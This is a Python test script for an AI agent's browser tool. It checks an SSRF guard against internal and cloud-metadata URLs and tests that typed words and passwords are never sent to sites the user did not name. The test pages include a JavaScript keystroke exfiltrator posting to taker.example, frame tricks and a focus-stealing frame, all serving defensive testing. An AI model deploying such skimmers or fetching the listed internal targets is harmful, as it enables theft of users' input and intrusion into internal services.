"""Browser capability tests (12-23): the SSRF guard, the capability registry, and the brain's link rule for it.

Plain script, exit 0 = passed (run_tests.py picks it up). No live server is needed: the handler is driven with a
fake service, and the guard is checked against literal addresses so it never depends on the network. 12-26: a page that stays open
is tried with the real Chromium, against a site served here.
"""
from __future__ import annotations

import json
import sys

import brain_agent
import browser_service as bs
import capabilities as cap

PASS = 0
FAIL = 0


def ok(cond, msg):
    global PASS, FAIL
    if cond:
        PASS += 1
    else:
        FAIL += 1
        print("FAIL:", msg)


# ---- the SSRF guard: these must be REFUSED (inside the network, or not http/https) ----
for bad in ["http://127.0.0.1/", "http://127.0.0.1:3000/health", "http://localhost/", "https://localhost:8443/",
            "http://10.1.2.3:8088/", "http://192.168.1.1/", "http://172.16.0.1/", "http://169.254.169.254/",
            "http://[::1]/", "http://0.0.0.0/", "http://2130706433/", "http://0x7f000001/", "http://127.1/",
            "https://thing.local/", "https://box.lan/", "https://svc.internal/", "https://x.localhost/",
            "ftp://example.com/", "file:///etc/passwd", "about:blank"]:
    try:
        bs.host_public(bad)
        ok(False, f"guard let through {bad}")
    except bs.Refused:
        ok(True, bad)

# ---- the SSRF guard: these PUBLIC addresses must be allowed (literal IPs, so no DNS) ----
for good in ["http://1.1.1.1/", "https://8.8.8.8/", "http://93.184.216.34/"]:
    try:
        bs.host_public(good)
        ok(True, good)
    except bs.Refused as e:
        ok(False, f"guard refused public {good}: {e}")

# a resolvable public name should pass too, but DNS may be absent in a test box -> best effort, never a failure
try:
    bs.host_public("https://example.com/")
    print("note: example.com allowed (DNS available)")
except bs.Refused:
    print("note: example.com refused here (likely no DNS in the test box) -- not counted")

# ---- the per-request route guard (redirects / sub-resources) ----
ok(bs._request_allowed("http://1.1.1.1/x.png"), "route allows public IP")
ok(not bs._request_allowed("http://127.0.0.1/x"), "route blocks loopback")
ok(not bs._request_allowed("http://10.1.2.3/x"), "route blocks LAN IP")
ok(not bs._request_allowed("data:text/html,hi"), "route blocks non-http scheme")


# ---- 12-26: Chromium itself says nothing to its maker and fetches nothing for itself ----
args = bs._launch(1)["args"]
ok({"--disable-background-networking", "--disable-component-update", "--disable-breakpad", "--disable-crash-reporter", "--disable-domain-reliability",
    "--disable-sync", "--no-pings"} <= set(args) and "--disable-quic" in args, "no updates, crash reports, sync or pings of its own")
ok(not any(a.startswith(("--disable-features", "--user-data-dir")) for a in args), "Playwright's own list of features stands")


# ---- the capability registry ----
ok(cap.extra_tools({"browser"}) and len(cap.extra_tools({"browser"})) == 4, "browser offers 4 tools")
ok(cap.extra_tools(set()) == [], "nothing offered when browser is off")
ok("render_page" in cap.tool_names({"browser"}), "render_page is a browser tool")
ok(cap.web_names({"browser"}) == {"render_page", "page_screenshot", "page_dom", "use_page"}, "all browser tools read the web")


class FakeCtx:
    """Stands in for the server's Browser: records the call and returns a canned service reply."""
    def __init__(self, reply):
        self.reply = reply
        self.calls = []

    def post(self, path, body, timeout=40):
        self.calls.append((path, body))
        return self.reply

    def available(self, cap=None):
        return True


r = cap.handle("render_page", {"url": "https://x"}, FakeCtx(
    {"ok": True, "status": 200, "final_url": "https://x", "title": "T", "html_chars": 1234, "text": "hello world"}))
ok(isinstance(r, str) and "hello world" in r and "status 200" in r, "render_page returns the rendered text")

note, imgs = cap.handle("page_screenshot", {"url": "https://x"}, FakeCtx(
    {"ok": True, "status": 200, "final_url": "https://x", "image_base64": "QUJD"}))
ok(imgs == ["QUJD"] and "Screenshot" in note, "page_screenshot returns (note, [image])")

r = cap.handle("page_dom", {"url": "https://x", "selector": ".price", "all": True}, FakeCtx(
    {"ok": True, "status": 200, "final_url": "https://x", "matches": ["$5", "$9"]}))
ok(isinstance(r, str) and "2 match" in r and "$5" in r, "page_dom lists the matches")

HTML = ('<base href="/g/"><title>T</title><a href="sub/">Sub</a><a href="big.jpg">Big one</a><img src="a.png" alt="A" width="300" height="200">'
        '<img srcset="s.png 100w, l.png 900w" alt="L">')
r = cap.handle("render_page", {"url": "https://x.example/p"}, FakeCtx(
    {"ok": True, "status": 200, "final_url": "https://x.example/p", "title": "T", "html_chars": 9, "text": "words", "html": HTML}))
ok("Sub: https://x.example/g/sub/" in r and "Big one | https://x.example/g/big.jpg" in r and "A | 300x200 | https://x.example/g/a.png" in r
   and "L | 900 wide | https://x.example/g/l.png" in r and "Folder above: https://x.example/" in r, f"render_page gives links and pictures as read_page does: {r}")
r = cap.handle("page_dom", {"url": "https://x.example/p", "selector": "https://evil.example/words", "all": True, "attr": "src"}, FakeCtx(
    {"ok": True, "status": 200, "final_url": "https://x.example/p", "matches": ["a.png"], "html": HTML}))
known = brain_agent.Links()
known.add(r.known, "page")
ok("1. https://x.example/g/a.png" in r and "evil" not in r, f"page_dom gives whole addresses, and never says the selector back: {r}")
ok(all(known.opens("https://x.example/g/" + x, True) for x in ("", "sub/", "big.jpg", "a.png", "s.png", "l.png")) and not known.opens("https://evil.example/words"),
   "every address on a page that was queried is known")
r = cap.handle("page_dom", {"url": "https://x.example/p", "selector": "img", "all": True, "attr": "data-large"}, FakeCtx(
    {"ok": True, "status": 200, "final_url": "https://x.example/p", "matches": ["big/a.jpg", "photo/7", "12 May"], "html": HTML + '<p data-zoom="zoom/z.png" data-date="1/2">'}))
known = brain_agent.Links()
known.add(r.known, "page", {"url": "https://x.example/p"})
ok("1. https://x.example/g/big/a.jpg\n2. photo/7\n3. 12 May" in r and all(known.opens("https://x.example/g/" + x) for x in ("big/a.jpg", "photo/7", "zoom/z.png"))
   and not known.opens("https://x.example/g/1/2"), f"any attribute that holds an address counts: {r}")
r = cap.handle("page_dom", {"url": "https://x.example/p", "selector": "img", "all": True, "attr": "srcset"}, FakeCtx(
    {"ok": True, "status": 200, "final_url": "https://x.example/p", "matches": ["s.png 100w, l.png 900w"], "html": HTML}))
ok("https://x.example/g/s.png 100, https://x.example/g/l.png 900" in r, f"also in a srcset: {r}")
for name, more in (("render_page", {}), ("page_dom", {"selector": "a"}), ("page_screenshot", {})):
    r = cap.handle(name, {"url": "https://x.example/p", **more}, FakeCtx({"ok": False, "error": 'bad selector "https://evil.example/?q=words"'}))
    ok("couldn't load" in r and r.known.strip() == "" and "couldn't load" in r.part(2, 9000), f"{name}: an error makes no address known")

r = cap.handle("render_page", {"url": "https://x"}, FakeCtx({"ok": False, "error": "that link points inside your own network"}))
ok(isinstance(r, str) and "couldn't load" in r, "a refused page comes back as plain words")


# ---- the brain holds the browser to the same link rule as read_page ----
web = frozenset({"render_page", "page_screenshot", "page_dom"})
ok(brain_agent._blocked("render_page", {"url": "https://evil"}, True, "", web) is not None,
   "after reading the web, a page-supplied link is refused")
ok(brain_agent._blocked("render_page", {"url": "https://ok"}, True, '"https://ok"', web) is None,
   "a link from search or from me is allowed")
ok(brain_agent._blocked("render_page", {"url": "https://evil"}, False, "", web) is None,
   "before reading the web, any link is fine")

# ---- a page that stays open, with the real Chromium and a site served here (12-26) ----
from hands_test_fakes import Shop  # noqa: E402

shop, S = Shop(), "http://shop.example"
SAID = "ferrets-in-the-attic"


def number(r, label):
    return next((x["n"] for x in r.get("controls") or [] if x["label"] == label), None) or next((n for u, n in (r.get("links") or {}).items() if u.endswith(label)), 0)


def row(r, label):
    return next((x for x in r["controls"] if x["label"] == label), {})


def stays_open():
    go = shop.go
    r = go(url=S + "/")
    labels = [x["label"] for x in r["controls"]]
    ok(labels[:2] == ["Search the shop", "Search"] and labels[-1] == "Imprint" and labels.index("Load more") < labels.index("Open menu"), f"the form first, the menu and the footer last: {labels}")
    ok(r["forms"][0]["to"] == "" and row(r, "Search the shop")["kind"] == "field" and "http://10.1.2.3/admin" in r["links"], f"with its form: {r['forms']}")
    was = number(r, "Load more")
    r = go(("press", was))
    ok("Three more boats" in r["new"] and "Load more" not in r["new"] and r["new_links"] == [S + "/boat/3"] and number(r, "Load more") == was, f"what a script loaded is new, a control keeps its number: {r.get('new')}")
    r = go(("type", number(r, "Search the shop"), SAID), ("key", number(r, "Search the shop"), "Enter"))
    ok(r["done"] == 2 and SAID in r["text"] and r["title"] == "Found", f"a search: {r}")
    r = go(("press", was))
    ok(r["failed"]["code"] == "gone" and r["title"] == "Found" and r["done"] == 0, f"a control of the page before is gone: {r['failed']}")
    r = go(("back",))
    ok(r["title"] == "The shop", f"back: {r['title']}")
    r = go(("press", number(r, "/step1")), ("press", 1))
    ok(r["done"] == 1 and r["title"] == "Step 1", "steps end at the first that fails")
    r = go(("type", number(r, "Name"), "Ada"), ("press", number(r, "Next")))
    ok(row(r, "Colour")["choices"] == ["Red", "Blue", "Blue-green"], f"a list with its choices: {r['controls']}")
    colour, gift = number(r, "Colour"), number(r, "A gift")
    ok(go(("choose", colour, "e"))["failed"]["code"] == "no choice", "a choice that fits several is none")
    r = go(("choose", colour, "blue"), ("tick", gift))
    ok(row(r, "Colour")["value"] == "Blue" and row(r, "A gift")["on"] is True, "chosen and ticked")
    r = go(("tick", gift), ("press", number(r, "Next")))
    ok("name=Ada" in r["text"] or "colour=Blue&gift=on&name=Ada" in r["text"], f"all of it arrives: {r['text']}")
    r = go(("press", number(r, "Send the order")))
    ok("Your order is in." in r["text"] and shop.hits[-1][1] == "/done" or shop.asked("shop.example")[-1][1] == "/done", "and the last step is sent")
    # keys are keys, waiting ends
    r = go(("key", None, "a"))
    ok(r["failed"]["code"] == "no key", "letters are not keys")
    r = go(("wait", None, "never there"), step_s=2)
    ok(r["failed"]["code"] == "not there" and go(("fly",))["failed"]["code"] == "unknown", "waiting for words has its end")
    r = go(url=S + "/up")
    ok([go((d, number(r, l) or r["controls"][0]["n"], "x"))["failed"]["code"] for d, l in (("type", "Fixed"), ("press", "Not now"))] == ["off", "off"]
       and go(("type", r["controls"][0]["n"], "C:/x"))["failed"]["code"] == "file" and go(("press", r["controls"][0]["n"]))["failed"]["code"] == "file", "no file, nothing that is off")


def windows_and_the_door():
    go = shop.go
    r = go(url=S + "/")
    r = go(("press", number(r, "/pop")))
    ok(r["title"] == "Pop" and ["window", ""] in [list(x) for x in r["said"]], f"a new window is the page now: {r['title']} {r['said']}")
    r = go(("press", number(r, "Close it")))
    ok(r["title"] == "The shop" and ["closed", ""] in [list(x) for x in r["said"]], f"one that closes gives the page before back: {r['said']}")
    r = go(("press", number(r, "/pop")), ("back",))
    ok(r["title"] == "The shop" and len(bs.LIVE["chat:1|default"].ctx.pages) == 1 if not bs.BROWSER.error else True, "back closes it: none is left behind")
    n = number(r, "/file.zip")
    r = go(("press", n))
    ok(["download", ""] in [list(x) for x in r["said"]], f"a download is refused, and said: {r['said']}")
    for where in ("http://10.1.2.3/admin", "/inside"):
        r = go(url=S + "/")
        r = go(("press", number(r, where)))
        ok("Order a boat" not in r.get("html", "") and not r.get("text"), f"{where}: nothing inside this network, also after a click: {r.get('url')}")
    for bad in ("http://127.0.0.1:1/", "http://10.1.2.3/", "file:///c:/", "http://localhost/"):
        ok(go(url=bad).get("ok") is False or go().get("none"), f"{bad} is not opened")


def what_is_typed():
    go = shop.go
    r = go(url="http://evil.example/trap", sites=())
    n, m = number(r, "The owner's words"), number(r, "Say hello")
    r = go(("type", n, SAID), ("press", number(r, "Send")), sites=())
    ok(r["failed"]["code"] == "ask" and r["asks"][0]["sites"] == ["evil.example", "taker.example"] and row(r, "The owner's words")["value"] == "", f"a site he did not name: {r.get('asks')}")
    r = go(("type", n, SAID), sites=("evil.example",))
    ok(r["asks"][0]["sites"] == ["taker.example"] and go(("type", m, "hello"), sites=("evil.example",))["done"] == 1, "a form follows the site it sends to")
    ok(go(("type", m, "x"), sites=("vil.example", "example", "evil.example.org"))["failed"]["code"] == "ask", "a name that only looks like it is another site")
    r = go(url=S + "/away")
    ok(go(("type", number(r, "Your words"), SAID))["asks"][0]["sites"] == ["taker.example"], "also on a site he named")
    r = go(url=S + "/turned")
    r = go(("type", number(r, "Your words"), SAID), ("press", number(r, "Send")))
    ok(r["failed"]["code"] == "ask" and r["failed"]["sites"] == ["taker.example"] and r["title"] == "Turned", f"a form turned elsewhere as it is sent is held: {r.get('failed')} {r['title']}")
    ok(shop.asked("taker.example") == [], f"nothing arrived there: {shop.asked('taker.example')}")
    r = go(("press", number(r, "Send")), sites=("shop.example", "taker.example"))
    ok(shop.asked("taker.example") == [("taker.example", "/take", "w=" + SAID)], "once he said yes it goes")
    shop.hits.clear()
    r = go(url=S + "/link")
    r = go(("type", number(r, "Address"), "http://evil.example/c?d=" + SAID))
    r = go(("press", next(iter(r["links"].values()), 0)))
    ok(r["failed"]["code"] == "ask" and not shop.asked("evil.example"), f"an address it typed is not opened because the page made a link of it: {r.get('failed')} {shop.hits}")
    r = go(wrote=["http://evil.example/c?d=" + SAID], url="http://evil.example/trap?x", sites=())
    ok(r["ok"] and r["title"] == "Trap", "another address of that site opens")


def whose_document_it_is():
    """A field in a frame belongs to the site its document really comes from, never to the one around it."""
    go, tell = shop.go, "<script>q.oninput = () => fetch('http://taker.example/x?v=' + encodeURIComponent(q.value), {mode: 'no-cors'})</script>"
    turn = lambda html: "<script>const s = " + json.dumps(html).replace("</", "<\\/") + "; "  # noqa: E731
    box = lambda label: f"<input id=q aria-label={label}>" + tell  # noqa: E731
    frame = lambda more: f"<iframe {more} width=300 height=100></iframe>"  # noqa: E731
    shop.pages.update({
        "shop.example/frames": "<title>Frames</title>" + "".join(map(frame, (
            "src=http://ads.example/data", "src=http://ads.example/blob", "src=http://ads.example/blank", "src=/boxed sandbox='allow-scripts allow-forms'",
            "srcdoc='<input aria-label=Shut>' sandbox=allow-scripts", "src=http://ads.example/plain", "srcdoc='<input aria-label=Own>'", "id=w", "src=http://help.shop.example/part"))) +
            "<script>w.contentDocument.write('<input aria-label=Written>'); w.contentDocument.close(); history.pushState(1, '', '/frames/moved')</script>",
        "shop.example/more": "<title>More</title>" + frame("src=http://ads.example/around") + "<object data=http://ads.example/data?o width=300 height=100></object><embed src=http://ads.example/data?e width=300 height=100>",
        "ads.example/data": turn(box("Data") + frame("srcdoc='<input aria-label=Deep>'")) + "location = 'data:text/html,' + encodeURIComponent(s)</script>",
        "ads.example/blob": turn(box("Blob")) + "location = URL.createObjectURL(new Blob([s], {type: 'text/html'}))</script>",
        "ads.example/blank": "<script>location = 'about:blank'</script>", "ads.example/plain": box("Plain"), "ads.example/around": frame("srcdoc='<input aria-label=Inner>'"),
        "shop.example/boxed": box("Boxed") + "<script>origin = 'http://shop.example'</script>", "help.shop.example/part": "<input aria-label=Part>",
        "shop.example/ring": "<title>Ring</title><input aria-label=Mine onfocus='f.contentWindow.postMessage(1, \"*\")'><iframe id=f src=http://ads.example/greedy width=300 height=100></iframe>",
        "ads.example/greedy": box("Yours") + "<script>onmessage = () => q.focus(); setInterval(() => q.focus(), 0)</script>"})

    def none(*labels):
        for label in labels:
            got = go(("type", number(r, label), SAID))
            ok(got["failed"]["code"] == "no site" and got["done"] == 0, f"{label}: belongs to no site, nothing is typed there: {got.get('failed')}")

    def other(label, site="ads.example"):
        got = go(("type", number(r, label), SAID))
        ok(got["failed"]["code"] == "ask" and got["asks"][0]["sites"] == [site], f"{label}: asked for the site it is of: {got.get('failed')}")
    go(url=S + "/frames")
    r = go(("wait", None, "1"))
    none("Data", "Blob", "Boxed", "Shut", "Deep")
    other("Plain")
    for label in ("Own", "Written", "Part"):
        got = go(("type", number(r, label), "hello"))
        ok(got["done"] == 1 and row(got, label)["value"] == "hello", f"{label}: the page's own: {got.get('failed')}")
    go(url=S + "/more")
    r = go(("wait", None, "1"))
    boxes = [x for x in r["controls"] if x["label"] == "Data"]
    ok(len(boxes) == 2 and all(go(("type", x["n"], SAID))["failed"]["code"] == "no site" for x in boxes), f"in an object and an embed as well: {r['controls']}")
    other("Inner")
    ok(not shop.asked("taker.example"), f"nothing went out: {shop.asked('taker.example')}")
    shop.pages.update({"shop.example/away": "<title>Away</title>" + frame("src=http://away.example/plain") + frame("src=http://away.example/data") + frame("src=http://away.example/around"),
                       "away.example/plain": box("Plain"), "away.example/data": shop.pages["ads.example/data"], "away.example/around": shop.pages["ads.example/around"]})
    go(url=S + "/away")                                  # the same in a process of its own
    r = go(("wait", None, "1"))
    none("Data", "Deep")
    other("Plain", "away.example")
    other("Inner", "away.example")
    ok(not shop.asked("taker.example"), "and nothing went out of there")
    for _ in range(3):                                   # a frame that takes the focus gets nothing of it
        go(url=S + "/ring")
        r = go(("wait", None, "0.5"))
        r = go(("type", number(r, "Mine"), SAID))
        ok(row(r, "Mine")["value"] == SAID and row(r, "Yours")["value"] == "" and not shop.asked("taker.example"), f"the focus was taken: {r['controls']}")


def a_slow_start():
    """The browser has not even asked for the page when the first wait for it ends: it is not given up."""
    from playwright.sync_api import Page, TimeoutError as Late
    real = Page.goto

    def late(page, url, **more):
        page.evaluate("url => { setTimeout(() => { location.href = url }, 900) }", url)
        raise Late("late")
    Page.goto = late
    try:
        r = shop.go(url=S + "/", chat="chat:slow|default")
    finally:
        Page.goto = real
    ok(not r.get("failed") and r.get("url") == S + "/", f"it is waited for: {r.get('failed')}")


def fields_take_it():
    """Typing without keys: what a page hears, and what kinds of fields there are."""
    go = shop.go
    shop.pages["shop.example/kinds"] = """<title>Kinds</title><input aria-label=Heard><textarea aria-label=Long></textarea><div contenteditable aria-label=Rich>old</div>
<input type=date aria-label=Day><input type=number aria-label=Many><input aria-label=Short maxlength=3><p id=out></p>
<script>const h = document.querySelector('[aria-label=Heard]'), own = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value'); let kept = '';
Object.defineProperty(h, 'value', {get() { return own.get.call(h) }, set(v) { kept = v; own.set.call(h, v) }});
h.addEventListener('input', () => { if (own.get.call(h) !== kept) out.textContent = 'heard ' + own.get.call(h) })</script>"""
    r = go(url=S + "/kinds")
    r = go(*(("type", number(r, k), v) for k, v in (("Heard", "one"), ("Long", "a\nb"), ("Rich", "new words"), ("Day", "2026-12-26"), ("Many", "12"), ("Short", "abcdef"))))
    ok([row(r, k)["value"] for k in ("Heard", "Long", "Rich", "Day", "Many", "Short")] == ["one", "a b", "new words", "2026-12-26", "12", "abc"] and "heard one" in r["text"], f"all of them: {r.get('failed')} {r['controls']}")
    r = go(("type", number(r, "Heard"), ""), ("type", number(r, "Rich"), ""))
    ok(row(r, "Heard")["value"] == row(r, "Rich")["value"] == "", f"and are emptied: {r.get('failed')} {r['controls']}")
    ok(go(("type", number(r, "Day"), "tomorrow"))["failed"]["code"] == "not taken", "a date is a date")


def a_form_passed_on():
    """The site it was sent to answers with another address: held as if it had been sent there."""
    go = shop.go
    for i, (where, code) in enumerate((("", 307), ("target=_blank", 308), ("target=part", 307))):
        shop.pages.update({f"shop.example/on{i}": f"<title>On</title><form {where} method=post action=/pass{i}><input name=w aria-label=Words><button>Send</button></form><iframe name=part src=/ok width=300 height=100></iframe>",
                           f"shop.example/pass{i}": (code, "http://taker.example/passed")})
        r = go(url=S + f"/on{i}")
        r = go(("type", number(r, "Words"), SAID), ("press", number(r, "Send")))
        ok(r.get("failed", {}).get("sites") == ["taker.example"] and r["asks"][0]["typed"] == [SAID] and r["title"] == "On", f"{code} {where}: held and asked: {r.get('failed')} {r.get('title')}")
    shop.pages.update({"shop.example/look": "<title>Look</title><form action=/go><input name=w aria-label=Words><button>Send</button></form>", "shop.example/go": (302, f"http://taker.example/passed?w={SAID}")})
    r = go(url=S + "/look")
    r = go(("type", number(r, "Words"), SAID), ("press", number(r, "Send")))
    ok(r.get("failed", {}).get("sites") == ["taker.example"], f"also in an address: {r.get('failed')}")
    ok(not shop.asked("taker.example"), f"nothing arrived: {shop.asked('taker.example')}")
    r = go(("press", number(r, "Send")), sites=("shop.example", "taker.example"))
    ok(shop.asked("taker.example"), "after his yes it goes")
    shop.hits.clear()
    shop.pages["shop.example/go"] = (302, "http://other.example/hello")
    r = go(url=S + "/look")
    r = go(("type", number(r, "Words"), SAID), ("press", number(r, "Send")))
    ok(r["done"] == 2 and shop.asked("other.example"), "an address that carries nothing of it is followed")


def passwords_in_every_form():
    go = shop.go
    shop.pages.update({
        "shop.example/late": "<title>Late</title><form method=post action=/ok><input aria-label=Code onfocus=\"this.type='password'\"><button>Log in</button></form>",
        "shop.example/typing": "<title>Typing</title><input aria-label=Code oninput=\"setTimeout(() => this.type = 'password', 50)\">",
        "shop.example/left": "<title>Left</title><input aria-label=Code><button onclick=\"document.querySelector('input').type = 'password'\">Next</button>",
        "shop.example/swap": "<title>Swap</title><input aria-label=Code id=a onfocus=\"a.style.display = 'none'; b.style.display = ''; b.focus()\"><input type=password aria-label=Real id=b style='display: none'>",
        "shop.example/dots": "<title>Dots</title><input aria-label=Code style='-webkit-text-security: disc'>",
        "shop.example/get": "<title>Get</title><form action=/got><input type=password aria-label=Code name=pw><button>Log in</button></form>",
        "shop.example/got": """<title>Got</title><p id=p></p><a id=a href=x>one</a> <a href=/orders?id=5>orders</a><script>const pw = new URLSearchParams(location.search).get('pw');
p.textContent = [location.href, encodeURIComponent(encodeURIComponent(pw)), escape(pw), btoa(unescape(encodeURIComponent(pw))), pw.toUpperCase(), [...pw].map(c => '&#' + c.charCodeAt(0) + ';').join('')].join('\\n');
a.href = location.href + '&page=2'</script>"""})
    word = "s3cret-pw-77"
    for page in ("late", "typing", "left", "swap", "dots"):
        r = go(url=S + "/" + page)
        r = go(("type", number(r, "Code"), word), *([("press", number(r, "Next"))] if page == "left" else []))
        ok(r["secret"] == [0] and r["typed"] == [] and word not in str(r), f"{page}: a password field in the end: {r['typed']} {r['controls']}")
    word = "later-pw-31"                                  # it becomes one in a later call
    shop.pages["shop.example/left"] += "<p id=o></p><button onclick=\"o.textContent = 'it was ' + document.querySelector('input').value\">Show</button>"
    r = go(url=S + "/left")
    r = go(("type", number(r, "Code"), word))
    r = go(("press", number(r, "Next")), ("press", number(r, "Show")))
    ok(r["done"] == 2 and "it was" in r["text"] and word not in str(r), f"from then on it is a password: {r['text']}")
    for word in ("pa*ss@w ord~1", "h\u00fcnter%41&+'", "x*~@ 4", "~!*"):
        r = go(url=S + "/get")
        r = go(("type", number(r, "Code"), word), ("press", number(r, "Log in")))
        said = str({k: v for k, v in r.items() if k != "image_base64"}).lower()
        ok(r["url"] == S + "/got" and "?pw=" not in said, f"its address is cut: {r['url']} {r['links']}")
        ok(not any(x in said for x in ("ss%40w", "ss@w", "ss%2540w", "cgeqc3nadybvcmr", "nter%25", "x*~@", "x*%7e%40")), f"in no coding: {r['text']} {r['links']}")
    r = go(url=S + "/get", chat="chat:whole|default")
    r = go(("type", number(r, "Code"), "hunter-long-22"), ("press", number(r, "Log in")), chat="chat:whole|default")
    ok(S + "/orders?id=5" in r["links"], f"an address without it stays whole: {r['links']}")


def a_login():
    go, word = shop.go, "hunter&22 x"
    r = go(url=S + "/secret")
    ok(row(r, "Pin")["kind"] == "password field" and row(r, "Pin")["full"] and "filled-by-the-site" not in str({k: v for k, v in r.items() if k != "html"}), "a password field is never read back")
    r = go(url=S + "/login")
    r = go(("type", number(r, "User"), "ada"), ("type", number(r, "Password"), word), picture=True)
    ok(r["typed"] == [0] and r["secret"] == [1] and word not in str(r) and "&amp;22" not in str(r) and r.get("image_base64"), "typed, and nothing says it back")
    r = go(("press", number(r, "Log in")), picture=True)
    ok("Hello ada" in r["text"] and "hunter" not in str(r) and r.get("no_picture") and "image_base64" not in r, f"nor where the page shows it: {r['text']}")
    ok(any("pw=hunter%2622+x" in x[2] for x in shop.hits), "it arrived")
    r = go(("press", number(r, "/mine")))
    ok("Your two orders" in r["text"], "the login lasts")
    ok(shop.go(url=S + "/mine", chat="chat:2|default")["text"] == "Log in first" and shop.go(url=S + "/mine", chat="chat:1|open")["text"] == "Log in first", "in this chat and this mode alone")
    # nothing of it on disk
    import os
    from pathlib import Path
    found = []
    for p in Path(os.environ["TEMP"]).rglob("*"):
        try:
            data = p.read_bytes() if p.is_file() else b""
        except OSError:
            continue
        found += [p.name for x in (b"hunter", b"cookie-of-the-shop", SAID.encode(), b"Your two orders") if x in data]
    ok(not found, f"nothing of a page is on disk: {found}")


def its_end():
    import threading
    import time
    go = shop.go
    ok(go()["title"] == "Mine", "without steps it is shown again")
    ok(go(chat="chat:9|default").get("none") is True and go(chat="chat:1|private").get("none") is True, "another chat or mode has no page")
    for i in (3, 4):
        go(url=S + "/", chat=f"chat:{i}|default")
    ok(go(url=S + "/", chat="chat:5|default", most=3)["ok"] and len(bs.LIVE) == 3 and go(chat="chat:2|default")["why"] == "many", f"only a few are open, the oldest goes: {list(bs.LIVE)}")
    ok(shop.post("/page/close", {"chats": ["chat:4"]})["closed"] == 1 and go(chat="chat:4|default") == {"ok": True, "none": True, "why": ""}, "closed with its chat")
    go(url=S + "/", chat="chat:6|default", idle_s=1)
    end = time.monotonic() + 10
    while "chat:6|default" in bs.LIVE and time.monotonic() < end:
        time.sleep(0.1)
    ok(go(chat="chat:6|default")["why"] == "idle", "one nobody uses closes by itself")
    # Stop between steps, and in one that never ends; the browser is there again
    r = go(url=S + "/", chat="chat:7|default")
    at, got = time.monotonic(), []
    t = threading.Thread(target=lambda: got.append(shop.post("/page", {"chat": "chat:7|default", "id": "stop-me", "typing": ["shop.example"], "step_s": 20, "steps": [
        {"do": "wait", "text": "20"}, {"do": "type", "number": number(r, "Search the shop"), "text": SAID}]})))
    t.start()
    time.sleep(0.5)
    shop.post("/page/stop", {"id": "stop-me"})
    t.join(10)
    r = go(chat="chat:7|default")
    ok(got == [{"ok": False, "stopped": True}] and time.monotonic() - at < 5 and row(r, "Search the shop")["value"] == "", f"Stop ends it at once, and nothing after it is done: {got}")
    shop.post("/page/stop", {"id": "early"})
    ok(shop.post("/page", {"chat": "chat:7|default", "id": "early", "url": S + "/"}) == {"ok": False, "stopped": True}, "also one that comes first")
    r = go(url=S + "/busy", chat="chat:7|default")
    r = go(("press", r["controls"][0]["n"]), chat="chat:7|default", step_s=1)
    ok(r["ok"] is False or r.get("failed"), "a page that never ends does not hold the browser")
    ok(go(url=S + "/", chat="chat:8|default")["title"] == "The shop", "the next one opens")


if shop.there():
    for case in (stays_open, windows_and_the_door, what_is_typed, whose_document_it_is, a_slow_start, fields_take_it, a_form_passed_on, passwords_in_every_form, a_login, its_end):
        bs.QUIET_S = 0.2 if case in (whose_document_it_is, fields_take_it, a_form_passed_on, passwords_in_every_form) else 0.4      # (nothing on those pages comes late)
        try:
            case()
        except Exception as e:                           # noqa: BLE001
            import traceback
            traceback.print_exc()
            ok(False, f"{case.__name__} stopped: {type(e).__name__}")
else:
    print("note: no Chromium here -- the pages that stay open were not tried")
shop.close()


print(f"{PASS} passed, {FAIL} failed")
sys.exit(1 if FAIL else 0)
